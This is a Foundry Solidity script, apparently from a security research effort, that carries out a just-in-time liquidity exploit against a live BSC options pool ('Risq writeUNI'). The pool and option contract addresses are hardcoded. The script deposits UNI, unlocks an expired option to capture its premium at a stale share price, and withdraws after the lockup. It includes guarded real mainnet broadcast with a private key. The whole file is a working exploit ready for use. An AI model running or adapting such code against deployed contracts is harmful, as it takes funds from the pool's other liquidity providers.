// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import "forge-std/Test.sol";

interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IRisqPoolX is IERC20X {
    function token() external view returns (address);
    function totalSupply() external view returns (uint256);
    function totalBalance() external view returns (uint256);
    function lockedAmount() external view returns (uint256);
    function lockedPremium() external view returns (uint256);
    function availableBalance() external view returns (uint256);
    function lockupPeriod() external view returns (uint256);
    function lastProvideTimestamp(address) external view returns (uint256);
    function provide(uint256 amount, uint256 minMint) external returns (uint256 mint);
    function withdraw(uint256 amount, uint256 maxBurn) external returns (uint256 burn);
}

interface IRisqOptionX {
    function options(uint256) external view returns (
        uint8 state, address holder, uint256 strike, uint256 amount,
        uint256 lockedAmount, uint256 premium, uint256 expiration, uint8 optionType
    );
    function unlock(uint256 optionID) external;
}

/// Guarded broadcast script for EX-197 (Risq writeUNI stale-NAV premium JIT).
/// Default invocation WITHOUT --broadcast is a local simulation (no funds move).
/// Broadcast requires: --broadcast, PRIVATE_KEY env, RPC_URL env, CONFIRM_BROADCAST=YES.
/// ACTION=enter (approve + provide + unlock) or ACTION=exit (withdraw after 14-day lockup).
contract RisqJitBroadcast is Test {
    address constant POOL = 0x0a985cb13e44184405990c6eD0C717AaEcEd4666;
    address constant OPT  = 0x602849036425F037eFE22C329b766A4af05c322e;
    address constant UNI_ACTUAL = 0xBf5140A22578168FD562DCcF235E5D43A02ce9B1;

    function run() external {
        uint256 chainId = block.chainid;
        require(chainId == 56, "wrong chain: expected BSC chainId 56");

        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address attacker;
        bool simulated = true;
        if (pk != 0) {
            attacker = vm.addr(pk);
            simulated = false;
        } else {
            attacker = vm.envOr("ATTACKER", address(0xBEEF));
        }

        string memory action = vm.envOr("ACTION", string("enter"));
        uint256 x = vm.envOr("UNI_AMOUNT", uint256(1e18));

        IRisqPoolX pool = IRisqPoolX(POOL);
        IRisqOptionX opt = IRisqOptionX(OPT);
        IERC20X uni = IERC20X(UNI_ACTUAL);

        require(address(pool.token()) == UNI_ACTUAL, "unexpected pool token");
        require(pool.lockupPeriod() == 1209600, "lockupPeriod changed");
        (uint8 st, , , , uint256 optLocked, uint256 optPrem, uint256 optExp, ) = opt.options(0);
        require(st == 1, "option 0 not Active (already unlocked?)");
        require(optExp < block.timestamp, "option 0 not expired");
        require(optLocked > 0 && optPrem == 148590471161417012, "locked premium changed");

        if (keccak256(bytes(action)) == keccak256(bytes("enter"))) {
            require(x > 0, "UNI_AMOUNT must be > 0");
            require(x <= 114e18, "UNI_AMOUNT exceeds $500 budget at current price");
            if (simulated) {
                // local simulation only: fund a synthetic attacker so the path executes
                deal(UNI_ACTUAL, attacker, x + 1e18);
                vm.startPrank(attacker);
            } else {
                require(uni.balanceOf(attacker) >= x, "insufficient UNI balance");
                vm.startBroadcast(pk);
            }
            if (uni.allowance(attacker, POOL) < x) {
                require(uni.approve(POOL, type(uint256).max), "approve failed");
            }
            uint256 minted = pool.provide(x, 1);
            opt.unlock(0);
            if (simulated) vm.stopPrank(); else vm.stopBroadcast();
            emit log_named_uint("provided UNI wei", x);
            emit log_named_uint("minted writeUNI shares", minted);
            emit log_named_uint("unlocked premium UNI wei", optPrem);
            emit log_string("NEXT: wait 14 days (1209600s) then run ACTION=exit");
        } else if (keccak256(bytes(action)) == keccak256(bytes("exit"))) {
            uint256 shares = pool.balanceOf(attacker);
            require(shares > 0, "no writeUNI shares");
            require(pool.lastProvideTimestamp(attacker) + 1209600 <= block.timestamp, "14-day lockup not elapsed");
            require(pool.availableBalance() >= 1, "no available balance");
            uint256 amount = pool.totalBalance() * shares / pool.totalSupply();
            require(amount > 0, "withdraw amount zero");
            if (simulated) {
                vm.startPrank(attacker);
            } else {
                vm.startBroadcast(pk);
            }
            uint256 burned = pool.withdraw(amount, type(uint256).max);
            if (simulated) vm.stopPrank(); else vm.stopBroadcast();
            emit log_named_uint("withdrawn UNI wei", amount);
            emit log_named_uint("burned writeUNI shares", burned);
        } else {
            revert("ACTION must be enter or exit");
        }
    }
}
